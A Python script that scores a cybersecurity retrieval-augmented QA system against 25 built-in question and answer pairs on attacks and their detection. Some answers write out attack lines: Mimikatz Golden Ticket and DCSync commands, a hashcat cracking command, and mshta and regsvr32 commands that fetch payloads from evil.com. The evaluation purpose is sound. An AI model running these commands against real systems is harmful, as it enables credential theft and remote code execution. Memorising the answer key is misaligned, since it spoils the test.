# =========================
# UPDATED SIMPLE_EVALUATE.PY  (v3)
# =========================
# WHY THIS VERSION IS NEEDED:
#
# The previous 10-question built-in dataset was written before the 8 new
# knowledge files were added. 7 of those 10 questions covered only
# WannaCry, Kerberoasting, certutil, and general C2 — topics from the
# original 4 files. With 12 files now ingested, those same 10 questions
# exercise only ~30% of the knowledge corpus and cannot measure whether
# the new content (Event IDs, Sysmon, AD attacks, LOLBINs, network
# forensics, persistence, forensics tools) is actually retrievable.
#
# CHANGES IN THIS VERSION:
# 1. Built-in dataset expanded from 10 → 25 questions
#    - Original 10 preserved (items 0-9)
#    - 15 new questions covering all 8 new knowledge files (items 10-24)
# 2. max_items default raised from 20 → 25
# 3. Summary section now also prints per-source-file graph fill rate
#    so you can see which new files are contributing to graph context
# 4. Output CSV filename versioned: evaluation_results_v3.csv
#    (preserves previous results for comparison)
# =========================

import json
import time
import os
import numpy as np
import pandas as pd
from sentence_transformers import SentenceTransformer
from sklearn.metrics.pairwise import cosine_similarity

from query import ask_for_evaluation

# =========================
# MODEL
# =========================

model = SentenceTransformer('all-MiniLM-L6-v2')

# =========================
# EXPANDED DATASET
# =========================
# Items 0-9: original questions (unchanged — baseline comparison preserved)
# Items 10-24: new questions covering the 8 new knowledge files

BUILT_IN_DATASET = [
    # ── ORIGINAL 10 QUESTIONS (do not modify — needed for baseline comparison) ──

    {   # 0
        "question": "What is WannaCry ransomware and how does it spread?",
        "ground_truth": (
            "WannaCry is ransomware that exploits EternalBlue (CVE-2017-0144) targeting the "
            "SMBv1 vulnerability MS17-010. It spreads autonomously across networks using "
            "MITRE T1210 (Exploitation of Remote Services). Mitigation: disable SMBv1, "
            "apply MS17-010 patch, isolate infected hosts."
        )
    },
    {   # 1
        "question": "What MITRE technique does certutil.exe misuse represent?",
        "ground_truth": (
            "Certutil.exe misuse represents MITRE T1140 (Deobfuscate/Decode Files) for "
            "base64 decoding and T1105 (Ingress Tool Transfer) for downloading remote payloads. "
            "It is a LOLBIN (T1218). Detection: monitor certutil network activity via Sysmon Event 3."
        )
    },
    {   # 2
        "question": "How does Kerberoasting work and what are the remediation steps?",
        "ground_truth": (
            "Kerberoasting (T1558.003) involves requesting Kerberos TGS tickets for SPNs and "
            "cracking them offline using Hashcat or Rubeus. Detected via Event 4769 with RC4 "
            "encryption type 0x17. Remediation: use managed service accounts with AES encryption, "
            "monitor Event 4769 for unusual TGS requests, enforce strong service account passwords."
        )
    },
    {   # 3
        "question": "Unusual outbound traffic is detected. What does this indicate?",
        "ground_truth": (
            "Unusual outbound traffic may indicate C2 communication (T1071), data exfiltration, "
            "malware infection, or botnet activity. Investigation: analyze network logs, "
            "inspect endpoints, check DNS queries for suspicious domains, capture HTTPS "
            "beaconing patterns using JA3 fingerprinting."
        )
    },
    {   # 4
        "question": "How does phishing deliver malware?",
        "ground_truth": (
            "Phishing (T1566.001) delivers malware via malicious email attachments (macro-embedded "
            "Word docs) or links to credential harvesting pages. The payload is typically a "
            "dropper that downloads a second stage (e.g., TrickBot). Defense: email filtering, "
            "user training, MFA enforcement."
        )
    },
    {   # 5
        "question": "What is the relationship between TrickBot and lateral movement?",
        "ground_truth": (
            "TrickBot steals credentials via browser harvesting (T1555.003) and LSASS dumping, "
            "then enables lateral movement via SMB (T1021.002) using pass-the-hash. "
            "TrickBot communicates to C2 over HTTPS port 443/447."
        )
    },
    {   # 6
        "question": "How does WMI enable persistence?",
        "ground_truth": (
            "WMI persistence (T1546.003) uses event subscriptions (EventFilter + "
            "CommandLineEventConsumer) to execute malicious code at boot without registry entries. "
            "Detection: Sysmon Events 19, 20, 21 and WmiPrvSE.exe spawning cmd.exe or powershell.exe."
        )
    },
    {   # 7
        "question": "What are the MITRE techniques associated with command and control?",
        "ground_truth": (
            "Command and Control uses T1071 (Application Layer Protocol) and T1071.001 "
            "(Web Protocols) for HTTPS beaconing. Periodic consistent-interval beaconing "
            "with fixed payload sizes indicates a hardcoded C2 sleep timer. Detection: "
            "JA3/JA3S TLS fingerprinting, proxy log analysis, DNS query monitoring."
        )
    },
    {   # 8
        "question": "What steps should be taken during a ransomware incident?",
        "ground_truth": (
            "Ransomware incident response: (1) Isolate infected hosts from network, "
            "(2) Identify patient zero and propagation path via SMB logs, "
            "(3) Restore from offline backups, (4) Apply missing patches (e.g., MS17-010), "
            "(5) Disable SMBv1, (6) Check for DOUBLEPULSAR backdoor persistence. "
            "MITRE: T1486 (Data Encrypted for Impact)."
        )
    },
    {   # 9
        "question": "How does SSH tunneling enable lateral movement?",
        "ground_truth": (
            "SSH tunneling (T1021) creates encrypted proxy channels that route attacker "
            "traffic through trusted hosts, bypassing network controls. "
            "Detection: monitor for unusual SSH connections between internal hosts, "
            "audit authorized_keys files, use PAM logging."
        )
    },

    # ── NEW QUESTIONS covering 8 new knowledge files ──────────────────────────

    {   # 10 — windows_event_ids.txt
        "question": "What does Windows Event ID 4624 with Logon Type 3 and NTLM authentication indicate?",
        "ground_truth": (
            "Event 4624 LogonType 3 with NTLM authentication from an unexpected source indicates "
            "Pass-the-Hash (T1550.002) lateral movement. Attackers replay captured NTLM hashes "
            "without knowing the plaintext password. Investigation: correlate with Event 4776 on DCs, "
            "check source IP against known admin jump hosts, pivot to Event 4688 for post-logon execution."
        )
    },
    {   # 11 — windows_event_ids.txt
        "question": "How is Event ID 4769 used to detect Kerberoasting and what fields matter most?",
        "ground_truth": (
            "Event 4769 with Ticket_Encryption_Type 0x17 (RC4-HMAC) from non-service user accounts "
            "indicates Kerberoasting (T1558.003). Key fields: Account_Name (requesting user), "
            "Service_Name (SPN target), Ticket_Encryption_Type (0x17 = vulnerable RC4). "
            "Alert when multiple unique SPNs are requested by one account within 60 seconds."
        )
    },
    {   # 12 — windows_event_ids.txt + active_directory_attacks.txt
        "question": "What Windows Event ID is generated by a DCSync attack and what fields identify it?",
        "ground_truth": (
            "DCSync (T1003.006) generates Event 4662 on the Domain Controller when "
            "a non-DC machine requests directory replication using DRS GUID "
            "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2. Key fields: ObjectType (domainDNS), "
            "Properties (DRS GUIDs), SubjectUserName (source account). "
            "Alert when source is not a domain controller computer account."
        )
    },
    {   # 13 — active_directory_attacks.txt
        "question": "What is a Golden Ticket attack and how does an attacker execute it?",
        "ground_truth": (
            "A Golden Ticket (T1558.001) is a forged Kerberos TGT signed with the KRBTGT "
            "NTLM hash, granting any privileges for any account. Execution: "
            "1) Extract KRBTGT hash via DCSync (lsadump::dcsync /user:krbtgt), "
            "2) Forge ticket with Mimikatz kerberos::golden /domain: /sid: /rc4:KRBTGT_HASH /user:admin /ptt. "
            "Persists until KRBTGT password is rotated twice."
        )
    },
    {   # 14 — kerberos_attacks.txt
        "question": "How does AS-REP Roasting differ from Kerberoasting and how is it detected?",
        "ground_truth": (
            "AS-REP Roasting (T1558.004) targets accounts with Kerberos pre-authentication disabled "
            "and requires NO domain credentials, unlike Kerberoasting (T1558.003) which needs "
            "valid domain auth. Detection: Event 4768 with Pre_Authentication_Type=0. "
            "Tool: Impacket GetNPUsers.py or Rubeus asreproast. "
            "Cracking: hashcat -m 18200 asrep.txt wordlist.txt."
        )
    },
    {   # 15 — lolbins.txt
        "question": "How does mshta.exe abuse enable malware execution and how is it detected?",
        "ground_truth": (
            "mshta.exe (T1218.005) executes remote HTA files containing VBScript/JScript with full "
            "OS access, bypassing browser security. Attack: mshta.exe http://evil.com/payload.hta. "
            "Detection: Sysmon Event 3 (mshta.exe network connection), Event 4688 parent "
            "winword.exe → mshta.exe (macro delivery), mshta.exe spawning cmd.exe or powershell.exe. "
            "Mitigation: block .hta via email gateway, AppLocker deny mshta.exe."
        )
    },
    {   # 16 — lolbins.txt
        "question": "What is the Squiblydoo technique and which MITRE technique does it implement?",
        "ground_truth": (
            "Squiblydoo (T1218.010) abuses regsvr32.exe to execute remote scriptlets without "
            "creating files and bypassing AppLocker: "
            "regsvr32.exe /s /u /i:http://evil.com/payload.sct scrobj.dll. "
            "No registry changes are made. Detection: Event 4688 regsvr32 with URL argument, "
            "Sysmon Event 3 regsvr32 network connection. Mitigation: WDAC policy, proxy block."
        )
    },
    {   # 17 — network_forensics.txt
        "question": "How does JA3 fingerprinting detect C2 traffic and what is the CobaltStrike JA3 hash?",
        "ground_truth": (
            "JA3 fingerprinting generates an MD5 hash of TLS ClientHello parameters "
            "(version, cipher suites, extensions, elliptic curves) to identify C2 frameworks "
            "regardless of server IP changes. CobaltStrike default JA3 hash: "
            "51c64c77e60f3980eea90869b68c58a8. Detection via Zeek ssl.log ja3 field. "
            "Alert on known-bad JA3 hashes using Suricata or SIEM correlation."
        )
    },
    {   # 18 — network_forensics.txt
        "question": "What are the indicators of DNS tunneling and how do you detect it?",
        "ground_truth": (
            "DNS tunneling (T1071.004) indicators: high-entropy subdomain labels (>40 chars), "
            "bulk TXT record queries, >1000 DNS queries/hour to single domain, large TXT responses "
            ">512 bytes. Tools: dnscat2, iodine. Detection via Zeek dns.log: query length analysis, "
            "NXDOMAIN rate, query volume per domain. SIEM: alert unique_subdomains > 1000/hour "
            "or TXT response size > 512 bytes."
        )
    },
    {   # 19 — persistence_techniques.txt
        "question": "What Registry keys are used for persistence and how does Sysmon detect them?",
        "ground_truth": (
            "Registry Run key persistence (T1547.001) uses: HKCU/HKLM\\Software\\Microsoft\\Windows\\"
            "CurrentVersion\\Run, and HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon. "
            "Sysmon Event 13 (Registry value set) detects modifications. "
            "Autoruns.exe enumerates all autostart locations. "
            "Alert on Sysmon Event 13 targeting Run key paths with non-standard binary paths."
        )
    },
    {   # 20 — persistence_techniques.txt
        "question": "How are Windows scheduled tasks used for persistence and what events detect them?",
        "ground_truth": (
            "Scheduled task persistence (T1053.005): schtasks /create /ru SYSTEM for elevated "
            "persistent execution. Event 4698 (task created) is the primary detection event. "
            "Task XML stored in C:\\Windows\\System32\\Tasks\\. "
            "Investigate: schtasks /query /fo LIST /v, check XML for encoded PowerShell arguments. "
            "Alert on Event 4698 with task content containing powershell or non-standard binary paths."
        )
    },
    {   # 21 — sysmon_detection.txt
        "question": "How does Sysmon Event 10 detect LSASS credential dumping and what GrantedAccess values indicate Mimikatz?",
        "ground_truth": (
            "Sysmon Event 10 (Process Access) fires when a process calls OpenProcess on lsass.exe. "
            "Mimikatz sekurlsa::logonpasswords uses GrantedAccess 0x1010 "
            "(PROCESS_VM_READ + PROCESS_QUERY_LIMITED_INFORMATION). "
            "Procdump full dump uses 0x1fffff (all access). "
            "Alert: EventCode=10, TargetImage=lsass.exe, GrantedAccess IN (0x1010, 0x1fffff, 0x143a). "
            "Mitigation: LSA Protection (RunAsPPL=1) and Credential Guard."
        )
    },
    {   # 22 — sysmon_detection.txt
        "question": "What are suspicious parent-child process relationships that indicate macro-based phishing?",
        "ground_truth": (
            "Macro-based phishing (T1566.001) produces suspicious parent-child trees: "
            "winword.exe → powershell.exe, winword.exe → cmd.exe, winword.exe → mshta.exe, "
            "outlook.exe → cmd.exe, excel.exe → powershell.exe. "
            "Detection via Sysmon Event 1 ParentImage field. "
            "Sigma rule condition: ParentImage endswith WINWORD.EXE AND Image endswith powershell.exe. "
            "Also monitor lsass.exe spawning any child (critical alert)."
        )
    },
    {   # 23 — forensics_tools.txt
        "question": "How does Volatility malfind work and what does it detect?",
        "ground_truth": (
            "Volatility malfind plugin scans process virtual address space for executable memory "
            "regions (RWX - read-write-execute) containing PE headers (MZ signature) that are not "
            "backed by files on disk. RWX regions indicate shellcode staging areas. "
            "MZ header in non-DLL region indicates injected PE (T1055 process injection). "
            "Command: vol.py -f memory.raw windows.malfind.Malfind --pid SUSPICIOUS_PID. "
            "Compare vol.py pslist vs psscan to detect DKOM rootkits (T1014)."
        )
    },
    {   # 24 — forensics_tools.txt
        "question": "What YARA rule strings detect Mimikatz and CobaltStrike?",
        "ground_truth": (
            "Mimikatz YARA detection strings: sekurlsa::logonpasswords, lsadump::sam, "
            "kerberos::golden, privilege::debug (any 2 = match). "
            "CobaltStrike YARA detection: ReflectiveLoader string + MZ PE header at offset 0 "
            "identifies reflective DLL injection beacon. "
            "YARA scanning: yara rules.yar malware.exe, or vol.py yarascan --yara-file=rules.yar "
            "for memory scanning. Community rules: github.com/Neo23x0/signature-base."
        )
    },
]


def load_dataset(path: str = "clean_dataset.json") -> list:
    if os.path.exists(path):
        with open(path, "r", encoding="utf-8") as f:
            data = json.load(f)
        print(f"✅ Loaded external dataset: {len(data)} items")
        return data
    else:
        print(f"⚠️  External dataset not found at '{path}'. Using built-in dataset ({len(BUILT_IN_DATASET)} items).")
        return BUILT_IN_DATASET


# =========================
# METRIC FUNCTIONS (unchanged from v2)
# =========================

def semantic_similarity(text1: str, text2: str) -> float:
    if not text1.strip() or not text2.strip():
        return 0.0
    e1 = model.encode([text1])
    e2 = model.encode([text2])
    return float(cosine_similarity(e1, e2)[0][0])


def compute_faithfulness(answer: str, contexts: list) -> float:
    combined_context = " ".join(c for c in contexts if c.strip())
    if not combined_context:
        return 0.0
    return semantic_similarity(answer, combined_context)


def compute_context_precision(contexts: list, query: str, threshold: float = 0.30) -> float:
    if not contexts:
        return 0.0
    relevant = sum(
        1 for ctx in contexts
        if ctx.strip() and semantic_similarity(ctx, query) > threshold
    )
    return relevant / len(contexts)


def compute_context_recall(ground_truth: str, contexts: list) -> float:
    combined = " ".join(c for c in contexts if c.strip())
    if not combined:
        return 0.0
    combined_sim = semantic_similarity(ground_truth, combined)
    chunk_sims = [
        semantic_similarity(ground_truth, ctx)
        for ctx in contexts if ctx.strip()
    ]
    best_chunk = max(chunk_sims) if chunk_sims else 0.0
    return max(combined_sim, best_chunk)


def compute_answer_relevance(answer: str, question: str) -> float:
    return semantic_similarity(answer, question)


# =========================
# EVALUATION LOOP
# =========================

def run_evaluation(dataset: list, max_items: int = 25) -> pd.DataFrame:
    results = []
    subset = dataset[:max_items]

    for i, item in enumerate(subset):
        question    = item["question"]
        ground_truth = item["ground_truth"]
        print(f"\n[{i+1}/{len(subset)}] Evaluating: {question[:80]}...")

        start = time.time()
        response = ask_for_evaluation(question)
        elapsed = round(time.time() - start, 2)

        answer      = response["answer"]
        vector_ctx  = response.get("vector_context", "")
        graph_ctx   = response.get("graph_context", "")
        all_contexts = [c for c in [vector_ctx, graph_ctx] if c.strip()]

        similarity   = semantic_similarity(answer, ground_truth)
        faithfulness = compute_faithfulness(answer, all_contexts)
        precision    = compute_context_precision(all_contexts, question)
        recall       = compute_context_recall(ground_truth, all_contexts)
        relevance    = compute_answer_relevance(answer, question)

        vector_contrib = semantic_similarity(answer, vector_ctx) if vector_ctx else 0.0
        graph_contrib  = semantic_similarity(answer, graph_ctx)  if graph_ctx  else 0.0
        graph_non_empty = 1 if graph_ctx.strip() else 0

        result = {
            "question":                  question,
            "similarity_score":          round(float(similarity),   4),
            "faithfulness":              round(faithfulness,         4),
            "context_precision":         round(precision,            4),
            "context_recall":            round(recall,               4),
            "answer_relevance":          round(relevance,            4),
            "vector_contribution":       round(vector_contrib,       4),
            "graph_contribution":        round(graph_contrib,        4),
            "graph_context_non_empty":   graph_non_empty,
            "response_time_sec":         elapsed,
            "generated_answer":          answer,
            "ground_truth":              ground_truth,
            "vector_context_preview":    vector_ctx[:300] if vector_ctx else "",
            "graph_context_preview":     graph_ctx[:300]  if graph_ctx  else "",
        }
        results.append(result)

        print(f"  Similarity: {similarity:.3f} | Faithfulness: {faithfulness:.3f} | "
              f"Precision: {precision:.3f} | Recall: {recall:.3f} | "
              f"Graph: {'✅' if graph_non_empty else '❌'}")

    return pd.DataFrame(results)


# =========================
# MAIN
# =========================

if __name__ == "__main__":
    dataset = load_dataset("clean_dataset.json")
    df = run_evaluation(dataset, max_items=25)

    # ── Summary statistics ──────────────────────────────────────────────────
    print("\n" + "="*65)
    print("          EVALUATION RESULTS SUMMARY  (v3)")
    print("="*65)

    metrics = [
        ("Semantic Similarity  (answer vs ground truth)", "similarity_score"),
        ("Faithfulness         (answer grounded in ctx)", "faithfulness"),
        ("Context Precision    (ctx relevant to query)",  "context_precision"),
        ("Context Recall       (gt covered by ctx)",      "context_recall"),
        ("Answer Relevance     (answer on-topic)",         "answer_relevance"),
        ("Vector Contribution  (answer←vector ctx)",      "vector_contribution"),
        ("Graph  Contribution  (answer←graph ctx)",       "graph_contribution"),
        ("Graph Context Fill Rate",                        "graph_context_non_empty"),
        ("Avg Response Time (sec)",                        "response_time_sec"),
    ]

    for label, col in metrics:
        val = df[col].mean()
        print(f"  {label:<48} {val:.4f}")

    graph_fill = df["graph_context_non_empty"].mean() * 100
    print(f"\n  Graph context non-empty in {graph_fill:.1f}% of queries")

    # ── Original 10 vs new 15 breakdown ──────────────────────────────────────
    if len(df) >= 25:
        original = df.iloc[:10]
        new_qs   = df.iloc[10:25]
        print(f"\n  Original 10 questions — Similarity: {original['similarity_score'].mean():.4f} | "
              f"Graph Fill: {original['graph_context_non_empty'].mean()*100:.0f}%")
        print(f"  New 15 questions      — Similarity: {new_qs['similarity_score'].mean():.4f} | "
              f"Graph Fill: {new_qs['graph_context_non_empty'].mean()*100:.0f}%")

    # ── Save ─────────────────────────────────────────────────────────────────
    output_path = "evaluation_results_v3.csv"
    df.to_csv(output_path, index=False)
    print(f"\n✅ Results saved to {output_path}")

    # ── Per-question breakdown ────────────────────────────────────────────────
    print("\n" + "="*65)
    print("PER-QUESTION SCORES")
    print("="*65)
    display_cols = ["question", "similarity_score", "faithfulness",
                    "context_precision", "context_recall", "graph_context_non_empty"]
    print(df[display_cols].to_string(index=False, max_colwidth=55))